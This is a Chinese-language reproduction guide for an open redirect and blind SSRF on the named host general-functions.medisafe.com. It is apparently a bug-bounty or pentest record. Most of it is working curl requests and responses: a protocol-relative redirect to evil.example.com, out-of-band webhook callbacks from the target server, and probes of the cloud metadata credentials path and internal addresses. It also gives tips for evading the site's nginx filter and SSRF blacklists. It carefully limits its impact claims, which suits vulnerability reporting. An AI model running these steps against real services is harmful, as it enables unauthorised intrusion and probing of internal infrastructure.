# 站点监控 /site-monitor/validate：url 零校验 → 开放重定向 + 服务端盲 SSRF

## 一、前提

- 接口匿名可达（无需账号 / Cookie / Token）。
- 需要一个 OOB 观察通道：webhook.site 免费 guest token（`POST https://webhook.site/token` 即得 uuid，无需注册），或自建 HTTP/DNS 回连。
- 本机若有代理，`--noproxy "*"`，否则反向对照会混入本机流量。

## 二、复现步骤

### 步骤 1 — 开放重定向（15 秒判定）

```bash
curl -sk --noproxy "*" -D - -o NUL \
  "https://general-functions.medisafe.com/site-monitor/validate?url=//evil.example.com"
```

```http
HTTP/1.1 303 
Content-Length: 0
Location: //evil.example.com
X-Frame-Options: DENY
```

任意 scheme 同样原样回显（实测均 303 + 原样 Location）：

```
javascript:alert(1)
data:text/html,<h1>x</h1>
file:///etc/passwd
gopher://127.0.0.1:11211/_x
```

→ 无协议白名单、无域名白名单。**但 303 只证明反射，不等于 SSRF。**

> ⚠ 修正（2026-11-07 复测）：query 里带字面 `http://` / `https://` 的变体会被**前置 nginx 直接 403**（118B 标准 403 页），与后端逻辑无关。裸域 `?url=example.com` 可绕 nginx 并回 303，但 `Location: example.com` 是**相对引用**，浏览器解析为 `<原host>/site-monitor/example.com`，并不构成跨站跳转——只能证明参数被原样消费。**真正可兑现的开放重定向形态是协议相对 `//host`**，它不在 nginx 的 `http://` 字面规则里，且浏览器会解析为 `https://host`。

### 步骤 2 — 建 OOB 通道

```bash
curl -s -X POST https://webhook.site/token --data ''
# {"uuid":"<YOUR_TOKEN>","expiry":604799,...}
```

用**两个独立 token** 互为对照；每次测试用唯一 marker 路径（`/<token>/ssrf-repro-1`、`-2` …）。

### 步骤 3 — 触发

```bash
curl -sk --noproxy "*" -D - -o NUL \
  "https://general-functions.medisafe.com/site-monitor/validate?url=https%3A%2F%2Fwebhook.site%2F<YOUR_TOKEN>%2Fssrf-repro-1"
```

```http
HTTP/1.1 303 
Location: https://webhook.site/<YOUR_TOKEN>/ssrf-repro-1
```

接口立即返回，服务端请求在后台**异步**发出（fire-and-forget）。
（2026-11-07 复测时该带 scheme 变体已被前置 nginx 403，首轮 2026-11-06 可通；两种形态都试，或改用 protocol-relative / 编码变体。）

### 步骤 4 — 取证

```bash
curl -s "https://webhook.site/token/<YOUR_TOKEN>/requests?sorting=newest"
```

```json
{"data":[{"method":"HEAD",
          "ip":"52.3.54.136",
          "as_name":"Amazon.com Inc.",
          "user_agent":"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36",
          "headers":{"referer":["https://www.google.com"]},
          "url":"https://webhook.site/<YOUR_TOKEN>/ssrf-repro-1",
          "created_at":"2026-11-06 20:04:58"}],
 "total":1}
```

判据（全部成立才算盲 SSRF）：

1. `method == HEAD`（方法固定，不是 GET/POST）
2. 来源 IP 属于目标侧（本例 `52.3.54.136`，PTR `ec2-52-3-54-136.compute-1.amazonaws.com`，ASN Amazon us-east-1）
3. 出现你设的唯一 marker 路径
4. UA/Referer 是目标服务端自己的特征（本例 Chrome/134 macOS + `Referer: https://www.google.com`）

两个独立 token 各收到 2 次，共 4 次（延迟约数秒到十几秒）。

### 步骤 5 — 反向对照（必做）

从**本机**直接 GET 同一个 webhook URL，再查 records：

```
method = GET, ip = <本机出口 IP>
```

只有本机流量、没有目标 IP 的 HEAD → 锁定 HEAD 由目标服务端发起。若本机 GET 与 HEAD 混在一起且无法区分来源，本步不成立，换独立渠道（dnslog / 自建 VPS）重测。

### 步骤 6 — 边界测试（决定报告口径）

| 测试 | 请求 | 结果 | 结论 |
|---|---|---|---|
| 云元数据 | `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/` | 303 `Location:` 原样 | 无 SSRF 黑名单，但**看不到响应体** |
| 黑洞内网 | `url=http://10.255.255.1:1234/` | 303 | 同上 |
| 时序 oracle | 黑洞 vs 正常域 vs 关闭端口 | 均 ~0.85s（0.80/0.84/0.86 vs 0.85/0.91/0.84） | 异步，**无时序 oracle** |
| 重定向跟随 | `httpbin.org/redirect-to?url=<OOB>` | 无第二次回连 | **不跟随重定向**，OOB 只证明第一跳 |
| 参数变体 | 追加 `returnStatus/verbose/debug/follow/method` 等 17 个 | 无行为变化 | 无可控开关 |
| 方法/位置 | POST body 传 `url` | 500 | 仅 query 参数有效 |

## 三、根因

`/site-monitor/validate` 把用户可控的 `url` 同时用于两个目的：

1. **反射**：原样写入 `303 Location`（开放重定向，未做 scheme/host 白名单）。
2. **服务端探活**：异步发起 `HEAD` 请求，未做目标地址过滤（无 RFC1918 / link-local 黑名单）。

## 四、能力上限（务必按此写报告）

`HEAD` + 无回显 + 不跟随重定向 + 异步 ⇒ 只能证明：

> 目标服务端向攻击者指定的任意主机发起了 HEAD 请求。

**不能**证明：读取 IMDS 临时凭据、读取内网页面/接口数据、通过响应差异判断内网端口存活（无回显且无时序 oracle）。

要升级，需要找同族里能控制方法（GET/POST）、能把响应体回显、或能跟随重定向的接口；本接口本身到此为止。

## 五、失败原因对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| webhook 只有你自己的 GET | SSRF 未触发 / url 被静默丢弃（异步队列、超时） | 换协议、主机名、多发几次；确认接口仍返回 303 |
| 返回 200 而非 303 | 接口逻辑已变（可能改成 JSON 校验） | 按新响应体重新判定，别硬套 |
| 返回 403 且是 nginx 标准页 | 前置规则拦了 query 里的字面 `http://` / `https://` | 改裸域或 `//host`，不是已修复 |
| Location 被编码/加前缀 | 有部分处理 | 测 `%2F%2F`、`@`、反斜杠、双重编码 |
| webhook token 取不到 records | guest token 过期（约 7 天）或 token 写错 | 重新 `POST /token` |
| 内网地址返回 400/403 | 存在 SSRF 黑名单 | 记录规则；试十进制 IP、IPv6 映射、rebinding 域名 |
| 169.254 无任何可观测差异 | IMDSv2 需 PUT + token，HEAD 本就取不到数据 | 属正常，不要写成「已获取云凭据」 |
| 本机与目标 IP 同时出现 | 混入自身流量 | 本机改走独立出口或只用 dnslog 渠道 |

## 六、关系与延伸

- 同类盲 SSRF 的「能力上限判定」方法与计时判据可参考 kb 条目 `title-only-ssrf-的能力上限判定与绕过测试矩阵-私网秒拒-vs-真实丢包的计时判据`（moomoo editor /link-title 场景）。
- 遇到能回显 title/正文的 URL 抓取接口，优先走「回显型 SSRF」而不是本条这种盲打。

## 七、补充实测（2026-11-07 02:52–02:53 UTC，同端点第二轮，finding 1373）

同一端点第二轮独立复核，补充**前置 nginx 过滤**这条关键坑：

| 请求 | 结果 |
|---|---|
| `GET /site-monitor/validate`（不带 url） | `422` + `{"extended_message":"Missing required query parameter: 'url'.","code":1001,"description":"Validation error"}` → 证明端点真实存在、`url` 是服务端消费的必填参数（排除 SPA 回落） |
| `?url=example.com`（裸域，无 scheme） | `303` + `Location: example.com` |
| `?url=zzz-openredir-9137.test`（换任意域） | `303` + `Location: zzz-openredir-9137.test` → Location 只随参数值变化，无白名单 |
| `?url=https://example.com`（带 http scheme） | **`403 Forbidden`（118B nginx 标准 403 页）** |

结论与用法：

- **前置 nginx 对 query 里出现字面 `http://` / `https://` 的请求直接 403**，与后端逻辑无关；先吃到 403 不要判「已修复」。
- 想验证「参数原样消费、无白名单」用裸域即可（回 303，Location = 参数值）。
- 想拿到**可兑现的跨站跳转**必须用协议相对形态 `?url=//evil.example.com`（303 + `Location: //evil.example.com`），浏览器解析为 `https://evil.example.com`。
- 裸域 `Location: example.com` 按 RFC 3986 是相对引用，浏览器会解析成 `https://<原host>/site-monitor/example.com`，**不能直接作为「官方域名→任意站点」的钓鱼链**；报告里别把裸域回显写成已实现外部跳转。